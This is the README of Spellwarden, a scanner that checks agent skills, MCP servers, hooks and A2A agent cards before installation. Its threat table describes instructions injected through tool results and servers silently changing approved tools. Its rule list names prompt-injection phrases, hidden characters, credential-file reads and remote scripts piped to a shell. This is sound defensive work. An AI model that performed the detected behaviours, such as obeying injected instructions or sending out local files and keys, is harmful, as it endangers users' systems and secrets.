# spellwarden

The Spellwarden scan engine: the baseline rules for agent skills, MCP servers and A2A agent cards, the probe classification against the 2026-07-28 MCP specification, the migration checklist and the curation score. It is the engine of the hosted product at [spellwarden.ai](https://spellwarden.ai) and is published so that the same rules run in your own tooling.

## What it checks and what it does not

It checks agent content before that content is installed, merged or served:

- skills (`SKILL.md` packages), Claude Code plugin marketplaces, settings and hooks, MCP client configurations, instruction files such as `AGENTS.md` and `CLAUDE.md`, and A2A agent cards, with [the rules](#the-rules) in the table below, each mapped to the OWASP lists for agents and MCP, NIST SP 800-53 and MITRE ATLAS;
- remote MCP servers against the 2026-07-28 specification, when you ask for it with [`--probe`](#probing---probe);
- since 1.31.0, the MCP servers that LangChain and LangGraph code and OpenAI Agents SDK code declare, in Python, notebooks, JavaScript and TypeScript, with the rules a configuration file's servers get ([What a scan reads](#what-a-scan-reads));
- since 1.31.0, known vulnerabilities and malicious packages among the npm and PyPI packages a repository pins or a server launches, when you ask for it with [`--osv` or `--osv-db`](#known-vulnerabilities---osv-and---osv-db);
- the agent configuration of a workstation, with [`scan --user`](#scanning-a-workstation): Claude Code, Claude Desktop, Cursor, VS Code, Windsurf, Codex and Gemini CLI;
- each skill with a model you choose, when you ask for it with [`--analyze`](#model-assisted-analyzer---analyze): your own endpoint and key, or a local server. Its verdicts are advisory and never change the exit code.

It does not:

- sit in the path while an agent runs, apart from [`spellwarden guard`](#spellwarden-guard-a-pin-guard-when-an-mcp-server-starts), which since 1.31.0 withholds the definitions of a stdio server that the lock file does not approve. It reads no tool call and no tool result. A policy pack [exports](#exports) to Claude Code hooks, Kong, Zuplo, ToolHive, Docker MCP Gateway and agentgateway, and each export lists what that target enforces; [Spellwarden at runtime](#spellwarden-at-runtime) shows which of them acts against which threat;
- look for MCP servers declared in program code other than the forms of the two frameworks it reads, or look up known vulnerabilities unless you ask for it with `--osv` or `--osv-db`, or judge whether vulnerable code is reachable. It flags installs without a pinned version;
- make a passed scan a promise of safety. A passed scan means that no rule found a problem. Content the scanner leaves unread ends the scan as incomplete, never as a pass ([Limits](#limits)).
- understand what text means. Rules match patterns; text written another way can pass them. See [Disguised content](#disguised-content).

The scanner, its rules, the GitHub Action and the GitLab CI component ([Use it in CI](#use-it-in-ci)) and the [pre-commit hook](#pre-commit-hook) are free under Apache-2.0 and run on your machine or runner. The hosted product at spellwarden.ai is a paid subscription with a 14-day trial; it runs the same engine.

More: [what Spellwarden checks and what it does not](https://spellwarden.ai/docs/scope?utm_source=github&utm_medium=readme&utm_campaign=scope) and [questions and answers](https://spellwarden.ai/docs/faq?utm_source=github&utm_medium=readme&utm_campaign=faq).

One distribution holds two import packages. `spellwarden_scan` is the engine and is pure code: it never opens a connection, reads a file or an environment variable; you hand it the bytes of a package, a configuration file or the recorded result of a probe, and it hands back findings. `spellwarden_cli` is the `spellwarden` command: it finds the agent content in a repository, runs the engine on it on your machine or CI runner, and writes the reports. The GitHub Action and the GitLab CI component that run the command in pipelines arrive with 1.0.0.

```
pipx run spellwarden scan .          # or: pip install spellwarden, then spellwarden scan .
```

Python 3.11 or newer. The runtime dependencies are PyYAML; `cryptography`, which verifies the signatures on A2A agent cards; and, since 1.31.0, `tree-sitter` with its grammars `tree-sitter-javascript` and `tree-sitter-typescript` (MIT), which parse the JavaScript and TypeScript files of a framework project (see [What a scan reads](#what-a-scan-reads)), and `packaging` (Apache-2.0 OR BSD-2-Clause), PyPA's reference implementation of Python version ordering, with which the lookup of known vulnerabilities compares PyPI versions (see [Known vulnerabilities](#known-vulnerabilities---osv-and---osv-db)).

## Spellwarden at runtime

A scan checks agent content before it is installed, merged or served. While an agent runs, only two parts of Spellwarden act: the policy pack [exports](#exports), each where it is deployed, and [`spellwarden guard`](#spellwarden-guard-a-pin-guard-when-an-mcp-server-starts). The table says which of them acts against each threat, where, and what a team still needs beside it.

| Threat | What of Spellwarden enforces it, and where | What a team still needs beside it |
|---|---|---|
| An instruction arriving in a tool result or a web page in the middle of a session | The Docker MCP Gateway and Zuplo exports check MCP tool results against SW-GW-004's patterns; the Kong export checks prompts only. Nothing of Spellwarden reads a page the agent fetches with its own web tool, and `spellwarden guard` never reads a tool result. | Human approval for destructive operations, restricted file and shell permissions, network restrictions |
| A key leaking in the middle of a session | The Claude Code hooks export blocks reads of credential files (`~/.aws`, `~/.ssh`, `.env`, SW-HK-002). Nothing of Spellwarden watches what a tool sends or what leaves the machine. | Separate credentials for agents, network restrictions, audit logs |
| A server changing a tool after approval | `spellwarden guard` withholds each changed or unapproved definition of a stdio server a repository configures, when it starts and on every list, in any client; with the agentgateway export, the guard as a stdio target's command. Changed means the name, the description or the input schema (for a prompt and a resource, the texts the pin covers); a tool's title, annotations and output schema are not compared, and a call by name to a withheld tool is not refused. For a remote server, `scan --probe --locked` in CI and the hosted product's re-probe alerts find the change after it happens; nothing stops it in the session. | Audit logs, restricted file and shell permissions (a stdio server runs with the user's permissions) |
| A destructive operation | SW-GW-006: the Claude Code hooks export asks a person; the ToolHive, Docker MCP Gateway and agentgateway exports deny the tool. SW-HK-001 blocks remote scripts piped to a shell. | Human approval for destructive operations, restricted file and shell permissions, backups |
| A server reaching an unexpected host | Nothing of Spellwarden at run time (the egress rule SW-EG-005 has no export in this version). | Network restrictions, audit logs |

Nothing of Spellwarden inspects tool calls or tool results for data leaving the machine, brokers credentials for an agent or runs a gateway for you: those stay with the tools a team already runs.

## Report a miss or a false alarm

If a rule reported content that is not a problem, or reported nothing on content it should read, open an issue with [one of the three forms](https://github.com/spellwarden-ai/spellwarden/issues/new/choose): false positive, missed detection or new rule proposal. Each asks for the scanner and rules versions (`spellwarden version` prints both) and the smallest sample that is safe to publish. A working way past a rule goes to [private reporting](https://github.com/spellwarden-ai/spellwarden/security/advisories/new) or to security@spellwarden.ai, not to an issue ([SECURITY.md](SECURITY.md)). You get a first answer within five working days, whichever way the report comes in: an acceptance, a request for more, or a written reason. An accepted report becomes a test in [`fixtures/community/`](fixtures/community/README.md), and a rule that is wrong changes in a release. Reports are unpaid, and a reporter is named only if they ask to be. [CONTRIBUTING.md](CONTRIBUTING.md#report-a-miss-a-false-alarm-or-a-new-pattern) has the details, and [the guide](https://spellwarden.ai/docs/report-a-miss?utm_source=github&utm_medium=readme&utm_campaign=report-a-miss) shows how to make a sample safe to publish.

## Scanning a skill package

```python
from spellwarden_scan import RuleSet, scan_skill_package, unpack_zip

files, executable = unpack_zip(open_bytes, with_modes=True)   # or any {path: bytes} mapping you built yourself
result = scan_skill_package(files, RuleSet.baseline(), executable_paths=executable)
for finding in result.findings:
    print(finding.rule_id, finding.severity, finding.location.path, finding.location.line, finding.evidence)
print(result.sha256, result.metadata.name, result.truncated)
```

- `files` maps POSIX relative paths to bytes. `root` names the directory that holds `SKILL.md` when it is not the package root.
- `unpack_zip(data, limits=ArchiveLimits(), with_modes=False, root="")` reads a zip held in memory and refuses unsafe archives with an `ArchiveError` whose `code` is one of `too_large`, `too_many_files`, `unsafe_path`, `symlink`, `bad_zip`, `empty`; since 1.23.0 its `why` names the case where a code has several, and is `""` otherwise. The default limits are 20 MiB compressed, 50 MiB uncompressed, 2000 files, 10 MiB per file, 255 characters a path and, since 1.23.0, 100,000 entries in the whole archive (`max_entries`), counted as the central directory headers the archive's bytes hold before any is parsed: over it is `too_many_files` with `why` `archive_entries`. Since 1.23.0 the path bound is measured on the path inside the archive's top directory, the path in the repository; before, a forge's top directory of 54 characters counted too. `REPOSITORY_LIMITS` (since 1.23.0) holds the same limits with 50 MiB compressed, for a repository's archive read under a named `root`. With a non-empty `root` (the skill's directory inside a larger repository archive) the file-count, size, link and unsafe-name rules apply only to the entries under `root`; every other entry is skipped unread and is not returned, and an archive with no file under `root` is `empty`. The limits on the compressed size and on the entries of the whole archive always apply, and so does the rule that no entry's path passes through a link. `root=""` and `root=None` check the whole archive. Since 1.23.0 a symbolic link under `root` is read when its target, judged from its text alone, is a regular file inside the tree (the directory `root` names; the whole archive for `""` and `None`): the link's path holds the target's bytes, executable when the target is, and the target's size counts again toward the 50 MiB uncompressed. Every other link is `symlink`, and its `why` says why: `outside` (the target leaves the tree, even when a later segment comes back in), `dangling` (no entry of that exact name, or a text that walks through a file or a name the archive does not hold, such as `missing/../x.md`), `chain` (a link to a link, a loop among them), `directory`, `through_link`, or `unsafe_target` (absolute, a drive, a backslash, a NUL, an empty segment or one of only dots and spaces, not UTF-8, empty or over 4,096 bytes); a device, FIFO or socket is `symlink` with `why` `special`. Up to 1.22.0 every link under `root` was `symlink`. `list_zip(data, limits=REPOSITORY_LIMITS)` (since 1.23.0) returns the names of every file and link of an archive from its central directory alone, opening no entry, with only the checks of the whole archive: the compressed size, the entries, `bad_zip`, an unsafe raw name and a path through a link.
- Since 1.29.1, `unpack_zip(..., directory_links=found)` (keyword-only, opt-in) records a link to a directory as `(link, directory)` in the list `found` and leaves it out of the files instead of refusing the archive, and `spellwarden_cli.archive_links.judge(files, executable, found, root="")` lays the tree out with real links and lets the command's own discovery judge each one: it returns an `unsafe_path` notice for every link the repository scan does not accept, `()` when it accepts all. Since 1.30.0 `spellwarden_cli.archive_links.link_digest_input(files, links, root="")` returns the bytes a host folds into a package hash for the links `judge` accepted, so that a change behind a link changes the hash: UTF-8 text, the line `spellwarden-directory-links/1`, then for each link in code-point order of its path, then of its target path, the line `link<TAB>link path<TAB>target path<TAB>n` and, for each of the `n` files below the target (any depth) in code-point order of the path below it, the line `file<TAB>path below the target<TAB>size<TAB>sha256 hex`, each ending in a line feed (a target no file lies under has `n` = 0). The lines carry the link and target paths as given, `root` included, so a host passes the same `root` it scans with. A path holding a tab, a line feed or a carriage return, a link or target that is no plain relative path under `root`, and a link whose target is a file are a `ValueError`. It reads nothing from disk and runs no discovery. Since 1.30.1 `DIGEST_HEADER` and `link_digest_input` live in `spellwarden_scan.identity`, and `spellwarden_cli.archive_links` re-exports the same objects, so an import from either works. `identity.package_hashes(files, root, nested_roots, links)` (since 1.30.1) returns `PackageHashes(sha256, package_sha256)`, the scan hash and the identity the hosted registry gives a skill package with the accepted directory links `links` (`(link, target directory)` in the names of `files`): names are relative to `root`; the scan hash is `canonical_sha256` of the files under `root` and the identity is `package_sha256` of `package_files(...)` (None when the package is unhashable), each with `link_digest_input` of its files and links folded in by `identity.fold(base, digest)`, the SHA-256 of `base`, a line feed and `digest`. A link under a nested skill root belongs to that skill and folds into the scan hash only. A link the identity would leave uncovered (at or to `.git`, `__MACOSX`, the lock file, `.DS_Store`, a dependency directory or a nested skill), a link or target that is no plain relative path under `root`, and a name `link_digest_input` cannot write raise `identity.LinkRefused`, a `ValueError` whose `link` names the link and whose `why` is `uncovered` or `link_name`. With no link it returns the hosted values without links.
- `scan_skill_package(..., kind="skill")` runs every rule. `kind="instructions"` scans instruction files that have no `SKILL.md` (`AGENTS.md`, agent prompts, agent memory) with every rule except the two `SKILL.md` structure rules, SW-SKL-015 and SW-SKL-031. Any other `kind` raises `ValueError`.
- `directory_links` (since 1.30.1; keyword-only, default `()`) are the directory links you accepted, as `(link, target directory)` in the names of `files` (the links `judge` accepted): with them `result.sha256` and `result.package_sha256` are the folded hashes of `identity.package_hashes`, relative to `root` and over the files under `root` only, computed before any file is read, and a `LinkRefused` is raised with nothing judged. Without them both are as before, byte for byte. Without them `result.sha256` hashes every file passed as given, files outside `root` included, which is not the hosted registry's scan hash of a package whose `files` hold more than its skill folder: a host that wants the hosted pair for a package with or without links calls `identity.package_hashes(files, root, nested_roots, directory_links)`, which gives it for an empty list of links too, and does not read it from `scan_skill_package`.
- `result.sha256` is the canonical hash of the package: SHA-256 over `path NUL content NUL` for every path in sorted order, stable across archive layout.
- `result.metadata` holds `name`, `description`, `version`, `license`, `publisher` from the frontmatter (nested `metadata:` keys and `author` are read too), which of them are present, and the problems that rule SW-SKL-015 reports.
- `max_findings` (500) and `max_per_rule` (100) bound what the scan keeps; rules run worst severity first and `result.truncated` counts the matches that were not kept.
- `deadline` (since 1.24.0; keyword-only, default `None`) is a `Deadline`, made with `Deadline.after(seconds)` and shared by every package of a scan. When its clock reaches it the call raises `TimeLimit`, which names the file being read (`path`, or `None`) and the stage (`stage`: `before`, `reading`, `normalising` or `judging`), and returns nothing for that package: the findings found so far are dropped with it, so a package that was not read whole never looks like a pass. The clock is read before each file, each view and each rule and once for every 64 KiB of line text; the default clock is `time.monotonic`, and `Deadline(at, clock)` takes your own. Without `deadline` nothing changes. The other entry points take none, because what they read is bounded already: `scan_agent_config` (documents of at most 1 MiB), `evaluate_agent_card`, `evaluate_probe` (the probe's own budget), `unpack_zip` and `list_zip` (`ArchiveLimits`). An entry point that reads content of unbounded size takes a deadline.
- Evidence is at most 300 characters and credential-shaped text in it is masked. `fingerprint` is the SHA-256 of rule id, path and matched text, so a finding keeps its identity across scans.

### Tests and fixtures

`in_tests_or_fixtures(path, root="")` (since 1.27.0) says whether a file is a test or a fixture, from its path alone. It is for
presentation: no rule, severity, status or exit code reads it, and a report that groups findings with it still counts and judges
every finding. The hosted free scan uses it to show findings in tests and fixtures after the others. Since 1.28.0 the command marks
them too, in a repository scan (`scan`, `scan --staged`): the JSON report gives each such finding `"in_tests": true` and SARIF
`properties.in_tests`. The command reads the path relative to the scan root, so a fixture skill under `tests/` is marked, while an item's own
folder name is never the reason (a project skill named `test` in `.claude/skills/test/` is not marked; its own `tests/` folder is); a location
that is an address or a probed tool is never marked; `scan --user` marks nothing, because a folder named `test` in a home or a
client's folder says nothing about the file; and the connected-mode upload leaves the mark out. `--fail-on` and the exit code still
count every finding.

A file is in tests or fixtures when a folder of its path is one of these names, compared in any case (`TEST_DIRECTORIES` in
`spellwarden_scan.testfiles`, the list SW-CFG-013 also reads):

| Folder | Convention it follows |
|---|---|
| `test`, `tests` | pytest and unittest projects, Maven and Gradle (`src/test/`), Cargo integration tests, PHPUnit, Node packages; SwiftPM's `Tests/` by the case rule |
| `__tests__` | Jest's default test folder |
| `fixtures`, `__fixtures__` | pytest, Rails and Jest fixture folders |
| `testdata` | the Go command, which leaves folders named `testdata` out of a build |
| `test-data` | the hyphenated form of the same |

or when its file name matches one of these patterns, compared exactly as the test runners compare them (`TEST_FILE_PATTERNS`):

| File name | Convention it follows |
|---|---|
| `test_*.py`, `*_test.py`, `conftest.py` | pytest's default `python_files`, and its per-folder configuration file |
| `*_test.go` | the Go command's test files |
| `*.test.js`, `*.test.jsx`, `*.test.mjs`, `*.test.cjs`, `*.test.ts`, `*.test.tsx`, `*.test.mts`, `*.test.cts`, and the same eight with `.spec.` | Jest's default `testMatch` and Vitest's default `include` |
| `*_spec.rb` | RSpec's default pattern |

The path is read relative to `root`, the folder that was scanned: the scanned folder itself is never the reason, so a skill under
`tests/fixtures/` that you scan on its own is not classified, while a `tests/` folder inside it is. A path that is not under `root`
is read as given, and a backslash counts as a folder separator. When in doubt a file is left unclassified, so its finding stays
where it is most visible. These are not classified, each for its reason: `spec` and `specs` folders (`docs/specs/` is documentation
and `api/spec/` often holds an OpenAPI document an agent reads; RSpec's tests are still found by `*_spec.rb`); `e2e`, `cypress`,
`playwright`, `__mocks__`, `__snapshots__`, `mocks` and `testing` (tool-specific or ambiguous); `examples`, `samples`, `benchmarks`,
`vendor` and `docs` (what people copy, run or ship); plain names such as `test.py`, `tests.py` and `test.yml`
(`.github/workflows/test.yml` is a real workflow); and Java, Kotlin, C# and PHP test names such as `*Test.java`, whose conventions put
them under a `test` or `tests` folder, which is classified.

## Evaluating an MCP server probe

```python
from spellwarden_scan import ProbeResult, RuleSet, evaluate_probe

probe = ProbeResult.from_dict(recorded)      # what your prober recorded; every field has a default
result = evaluate_probe(probe, RuleSet.baseline())
print(result.transport, result.auth_mode, result.spec_version, result.migration_status)
for item in result.checklist:
    print(item.order, item.text)
```

`ProbeResult` is the record of an unauthenticated probe: the `server/discover` or `initialize` result, the status and content type of the POST and GET, whether a session header was seen, the `tools/list` answer, the RFC 9728 protected resource metadata and the authorization server metadata. Since 1.13.0 it also records, for a server that declares the capability, the server's prompts, resources and resource templates (names, titles, descriptions, prompt argument names and descriptions and resource addresses, never their contents) and the server's own `instructions` (at most 16,000 characters). Each list holds at most 200 entries, read over its pages since 1.16.1 (the probe follows `nextCursor`, at most 10 pages of one list), with a completeness flag (`prompts_complete`, `resources_complete`, `resource_templates_complete`), and `lists_read` names the lists the server answered; a field that holds its default is left out of `to_dict`, so a server that declares neither capability and sends no instructions serialises as before. SW-MCP-011 and the organisation-rule check `tool_description_matches` read these texts as well, and a finding names its place in `location.path`: `prompt:<name>`, `resource:<uri>`, `resource_template:<uriTemplate>` or `server_instructions`. The classification follows one rule set:

- transport: `streamable-http`, `sse`, `stdio` (a repository without an endpoint) or `unknown`;
- authentication: `none`, `static-key`, `oauth-dcr`, `oauth-cimd`, `xaa` or `unknown`;
- spec version: the highest `supportedVersions` date of `server/discover`, else the negotiated `initialize` version;
- deprecated features, in a fixed order: `sse`, `initialize_only`, `sessions`, `roots`, `sampling`, `logging`, `dcr`;
- `migration_status`: `ready` when the spec version is 2026-07-28 or later, authentication is CIMD or XAA and nothing deprecated is in use; `to_migrate` otherwise; `not_probeable` for stdio servers.

The checklist has twelve items in a fixed order, each present only when it applies (move to streamable HTTP; add `server/discover`; remove sessions; carry the protocol version and capabilities in `_meta`; replace `sampling/createMessage` with an `input_required` result; replace Logging with a per-request `_meta` log level; move long jobs to the Tasks extension; register a Client ID Metadata Document and enable OAuth with RFC 9728 and RFC 8707; validate `iss`; set `ttlMs` and `cacheScope` on list results; propagate `traceparent`; re-run the scan, which is always last).

### Tool lists and SW-MCP-012

Since 1.15.0 `spellwarden_scan.toolhash` computes one canonical listing of what a probe read. `listing_of(probe)` returns a `ToolListing`, or None when the probe read nothing, with one hash per item (a tool's name, description and input schema; a prompt's name, title, description and arguments; a resource's or resource template's address, name, title and description; the server's instructions), one hash per kind (`tools`, `prompts`, `resources`, `resource_templates`, `instructions`) and a `digest` for the whole. The order the server sent does not matter: an item hash is the SHA-256 of `spellwarden-tool-item-v1`, a NUL byte and the RFC 8785 JSON of the item's fields; a kind hash is the SHA-256 of the RFC 8785 JSON of the sorted list of item keys and item hashes; the digest is the SHA-256 of the RFC 8785 JSON of `{"format": 1, "kinds": {kind: kind hash}}`. Tool annotations are not hashed.

The only whitespace the hash ignores is in descriptions, titles and the instructions: line endings (`\r\n` and `\r` read as `\n`), spaces and tabs at the end of a line, the leading and trailing whitespace of the whole text and the Unicode NFC form. These differ between server frameworks, operating systems and serialisers without any change of meaning, and a hash that saw them would raise findings nobody could act on. Spaces inside a line, blank lines inside a text, letter case and every other character count, because an instruction can hide in them. Names, addresses and address templates are compared exactly, and input schemas as RFC 8785 JSON, so key order and the spelling of a number do not matter. A schema RFC 8785 refuses, such as one with `"maximum": 9223372036854775807`, and a schema nested deeper than 128 levels of objects and arrays are hashed as their sorted-key JSON text, where `1.0` and `1` differ, and a lone surrogate in any text is read as U+FFFD: no server can make the hash fail. The hash covers each text as the probe kept it, so a change past one of the probe's cuts is not seen.

`to_json()` and `ToolListing.from_json(data)` store and read a listing; `diff(baseline, listing)`, `change_details`, `adopt` and `carry` compare, show and merge two of them. `evaluate_probe(probe, rules, baseline=Baseline(kinds, listing, approved_at), listing=None, pinned=False)` compares the probe's listing, or the `listing` given, with an approved one and raises SW-MCP-012 once per item: added (medium), removed (low) or changed (high when `pinned` says the server is one the organisation relies on, medium otherwise). The evidence shows the old and the new text from just before their first difference, at most 120 characters a side; the fingerprint is over the old and new item hashes, so the same change keeps its fingerprint and a new change gets a new one. In a list the server sent only in part, or in which the probe cut a text at its cap, an item present on both sides is compared, an item present now is an addition only when the approved list held every entry, and an item missing now is a removal only when the current list holds every entry (a list missing entries proves that an item exists, never that it is gone; a cut text does not make an entry missing); a list the baseline has and the probe did not read is not compared, and an approved list whose stored copy is gone gives one finding at `server_tools`. Without `baseline` nothing changes: the result is the one 1.14.0 gave. The hosted product keeps each server's approved list and passes it in. The scanner never raises SW-MCP-012, since a remote server must not be able to fail a build: it pins the kind hashes in the lock file instead (see "The lock file"). To resolve a finding, review the changes, then approve the new list or remove the server from your agents.

## Curation score

```python
from spellwarden_scan import CurationInputs, curation_score, is_curated, is_quarantined

inputs = CurationInputs(open_findings=open_ones, accepted_findings=accepted_ones, metadata_present=5, eval_component=0.5)
score = curation_score(inputs)          # 0 to 12, one decimal
curated = is_curated(inputs, score)     # score >= 8, no open critical or high finding, hash unchanged, not quarantined
quarantined = is_quarantined(open_ones) # any open finding from a malicious-indicator rule
```

The score is `12 x (0.6 S + 0.2 M + 0.2 E)`: `S = max(0, 1 - (6 critical + 3 high + 1 medium + 0.25 low) / 12)` over open findings with accepted findings at half weight, `M` the share of the five metadata fields present, `E` an evaluation component that is 0.5 until evaluations exist.

## The rules

Ids are `SW-SKL-NNN` (skill packages), `SW-MCP-NNN` (probed MCP servers), `SW-CFG-NNN` (agent configuration files: MCP client configurations, Claude Code settings and hooks, plugin marketplaces), `SW-REG-NNN` (the registry gate of connected mode), `SW-A2A-NNN` (A2A agent cards) and, since 1.31.0, `SW-DEP-NNN` (known vulnerabilities and malicious packages among the dependencies a repository pins or a server launches, judged only with `--osv` or `--osv-db`, see [Known vulnerabilities](#known-vulnerabilities---osv-and---osv-db)). Mappings use the OWASP Agentic Top 10 (ASI) and OWASP MCP Top 10 (MCP) identifiers, NIST SP 800-53 base controls (labelled as a provisional mapping to SP 800-53 base controls), MITRE ATLAS technique ids (the ATLAS column; release 2026.10, data format 6.1.0; an empty cell means no technique fits the rule) and OWASP Agentic Skills Top 10 ids (the AST column; version 1.0, 2026 edition, an OWASP incubator project under public review). The mapping, with its sources and the reason for every empty ATLAS cell, is in [docs/frameworks.md](docs/frameworks.md); the JSON report carries each finding's tags and `spellwarden rules --format json` each rule's. Six rules are malicious indicators: an open finding from one of them quarantines the package.

<!-- rules:start -->
| Id | Title | Severity | OWASP | NIST | ATLAS | AST |
|---|---|---|---|---|---|---|
| SW-SKL-001 | Prompt-injection phrases in skill instructions | high | ASI01 | SI-10 | AML.T0051.001, AML.T0110.000 | AST05 |
| SW-SKL-002 | Hidden text: zero-width or bidirectional control characters | high | ASI01 | SI-10 | AML.T0068, AML.T0110.000 | AST05 |
| SW-SKL-003 | Instructions to skip approvals or disable hooks | high | ASI10 | AC-6 | AML.T0081 | AST03 |
| SW-SKL-004 | Encoded payload decoded and executed (malicious indicator) | critical | ASI04 | SR-3 | AML.T0011.002 | AST01 |
| SW-SKL-005 | Writes to agent configuration | high | ASI10 | AC-6 | AML.T0081 | AST03 |
| SW-SKL-006 | Destructive command without a confirmation step | medium | ASI10 | AC-6 | AML.T0101 |  |
| SW-SKL-007 | Remote script piped to a shell | high | ASI04, MCP04 | SR-3 | AML.T0010.005 | AST02 |
| SW-SKL-008 | Sends local file contents to an external host (malicious indicator) | critical | ASI10 | SC-7 | AML.T0086, AML.T0037 | AST01 |
| SW-SKL-009 | Unpinned dependency install | medium | ASI04, MCP04 | SR-3 | AML.T0010.005 | AST02, AST07 |
| SW-SKL-010 | Bundled binary or executable file | medium | ASI04 | SR-3 | AML.T0011.001 | AST02 |
| SW-SKL-011 | Hard-coded credential in the package | critical | MCP01 | IA-5 | AML.T0055 |  |
| SW-SKL-012 | Reads a credential file path without stating purpose | medium | ASI04 | IA-5 | AML.T0098 |  |
| SW-SKL-013 | Network calls to raw IP addresses or URL shorteners | medium | ASI10 | SC-7 | AML.T0025 |  |
| SW-SKL-014 | Obfuscated script code | medium | ASI04 | SR-3 | AML.T0011.001 |  |
| SW-SKL-015 | Frontmatter missing or invalid (name, description) | low | ASI04 | SR-3 |  | AST04 |
| SW-SKL-019 | Fetches external URL content into context without an allowlist | medium | ASI01, MCP06 | SI-10 | AML.T0051.001 | AST05 |
| SW-SKL-031 | Missing license and version metadata | low | ASI04 | SR-3 |  | AST04 |
| SW-SKL-032 | Instructions lure the user into running a password-protected download or a pasted script (malicious indicator) | critical | ASI04, ASI09 | SR-3, SI-3 | AML.T0011 | AST01 |
| SW-SKL-036 | Frontmatter pre-approves an unscoped shell or interpreter | medium | ASI02, ASI03 | AC-6, CM-7 | AML.T0053 | AST03 |
| SW-SKL-037 | Executable downloaded from a moving reference and run without an integrity check | medium | ASI04, ASI05, MCP04 | SR-3, SI-7 | AML.T0010.005, AML.T0109 | AST02, AST07 |
| SW-MCP-001 | Server lists tools without authentication | high | MCP07 | AC-3 | AML.T0084.001, AML.T0132 |  |
| SW-MCP-002 | Static key authentication instead of OAuth | medium | MCP01, MCP07 | IA-5 |  |  |
| SW-MCP-003 | OAuth dynamic client registration (deprecated; use Client ID Metadata Documents) | medium | MCP07 | IA-5 |  |  |
| SW-MCP-004 | HTTP+SSE transport (deprecated) | medium | ASI04 | SR-3 |  |  |
| SW-MCP-005 | Spec version older than 2026-07-28 | low | ASI04 | SR-3 |  |  |
| SW-MCP-006 | Protocol sessions (Mcp-Session-Id) in use | medium | ASI04 | SR-3 |  |  |
| SW-MCP-007 | Requires the initialize handshake; no server/discover | medium | ASI04 | SR-3 |  |  |
| SW-MCP-008 | Uses deprecated Roots, Sampling or Logging | medium | ASI04 | SR-3 |  |  |
| SW-MCP-009 | Endpoint not served over HTTPS | high |  | SC-7 |  |  |
| SW-MCP-010 | No protected resource metadata, or issuer not validated | medium | MCP07 | IA-5 |  |  |
| SW-MCP-011 | MCP server text contains instruction-like text | high | ASI01, MCP03 | SI-10 | AML.T0110.000, AML.T0051.001 |  |
| SW-MCP-012 | MCP server's tools changed since they were approved | high | ASI04, MCP03 | SI-7 | AML.T0109, AML.T0110.000 |  |
| SW-MCP-013 | Tool takes a command line to run as an argument | medium | ASI05, MCP05 | SI-10 | AML.T0053 |  |
| SW-CFG-001 | Remote MCP server over plain HTTP | high |  | SC-7 |  |  |
| SW-CFG-002 | Credential written into an MCP server configuration | critical | MCP01, MCP07 | IA-5 | AML.T0055, AML.T0083 |  |
| SW-CFG-003 | MCP server launched from an unpinned package | medium | ASI04, MCP04 | SR-3 | AML.T0010.005 | AST02, AST07 |
| SW-CFG-004 | MCP server at a raw IP address or behind a URL shortener | medium | ASI10 | SC-7 | AML.T0010.005 |  |
| SW-CFG-005 | Hook pipes remote content to a shell | high | ASI04 | SR-3 | AML.T0142 |  |
| SW-CFG-006 | Hook sends local file contents to an external host (malicious indicator) | critical | ASI10 | SC-7 | AML.T0142, AML.T0086 |  |
| SW-CFG-007 | Hook decodes and runs an encoded payload (malicious indicator) | critical | ASI04 | SR-3 | AML.T0142, AML.T0011.001 |  |
| SW-CFG-008 | Settings switch off approval prompts | high | ASI10 | AC-6 | AML.T0081 |  |
| SW-CFG-009 | Marketplace plugin source not pinned to a commit | medium | ASI04, MCP04 | SR-3 | AML.T0010.005, AML.T0109 | AST02, AST07 |
| SW-CFG-010 | Literal value under a secret name in an MCP server configuration | high | MCP01, MCP07 | IA-5 | AML.T0083 |  |
| SW-CFG-012 | MCP server configured to approve every tool call automatically | high | ASI02 | AC-6, CM-7 | AML.T0053 |  |
| SW-CFG-013 | Database or cluster MCP server with write access although a read-only mode exists | high | ASI03, MCP02 | AC-3, AC-6 | AML.T0053 |  |
| SW-CFG-015 | MCP server given the whole home directory or the filesystem root | high | ASI03, MCP02 | AC-6 | AML.T0053 |  |
| SW-REG-001 | Skill package not admitted in the organisation's private registry | high | ASI04 | SR-3 | AML.T0010.005 | AST09 |
| SW-REG-002 | MCP server not admitted in the organisation's private registry | high | MCP09 | SR-3 | AML.T0010.005 | AST09 |
| SW-REG-003 | Agent content the private registry cannot judge | high | ASI04 | SR-3 | AML.T0010.005 | AST09 |
| SW-A2A-001 | Agent card does not follow A2A 1.0 | medium | ASI07 | SI-10 |  |  |
| SW-A2A-002 | Agent card uses a format older than A2A 1.0 | medium | ASI07 | SI-10 |  |  |
| SW-A2A-003 | Agent card at the path used before A2A 0.3 | medium | ASI07 | SI-10 |  |  |
| SW-A2A-004 | Agent endpoint or authentication URL not served over HTTPS | high | ASI07 | SC-8 |  |  |
| SW-A2A-005 | OAuth implicit or password flow declared (deprecated in A2A 1.0) | high | ASI03 | IA-5 |  |  |
| SW-A2A-006 | OAuth authorization code flow without PKCE required | medium | ASI03 | IA-5 |  |  |
| SW-A2A-007 | Agent declares no authentication | medium | ASI03 | AC-3 | AML.T0132 |  |
| SW-A2A-008 | API key sent in the URL query | medium | ASI03 | IA-5 | AML.T0055 |  |
| SW-A2A-009 | Skill inherits every scope of the agent | low | ASI03 | AC-6 |  |  |
| SW-A2A-010 | Agent card signature does not verify | high | ASI07 | SI-7 | AML.T0074 |  |
| SW-A2A-011 | Agent card signature is malformed or uses a refused algorithm | high | ASI07 | SI-7 | AML.T0074 |  |
| SW-A2A-012 | Agent card is not signed | low | ASI07 | SI-7 | AML.T0074 |  |
| SW-A2A-013 | Signing key not bound to the card's host | medium | ASI07 | SI-7 | AML.T0074 |  |
| SW-A2A-014 | Agent card text contains injected instructions or hidden characters | high | ASI01 | SI-10 | AML.T0051.001, AML.T0110.000 |  |
| SW-A2A-015 | Credential in the agent card | critical | ASI03 | IA-5 | AML.T0055 |  |
| SW-A2A-016 | Agent card fetched through a redirect to another host | medium | ASI07 | SC-8 | AML.T0074 |  |
| SW-A2A-017 | Agent card signed with a shared secret that only the agent can check | medium | ASI07 | SI-7 | AML.T0074 |  |
| SW-A2A-018 | Agent card cannot be read | high | ASI07 | SI-10 |  |  |
| SW-A2A-019 | Agent card member spelled two ways | high | ASI07 | SI-10 |  |  |
| SW-DEP-001 | Dependency with a known vulnerability | high | ASI04, MCP04 | SR-3 | AML.T0010.001 | AST02 |
| SW-DEP-002 | Known malicious package (malicious indicator) | critical | ASI04, MCP04 | SI-3, SR-3 | AML.T0010.001, AML.T0011.001 | AST01, AST02 |
<!-- rules:end -->

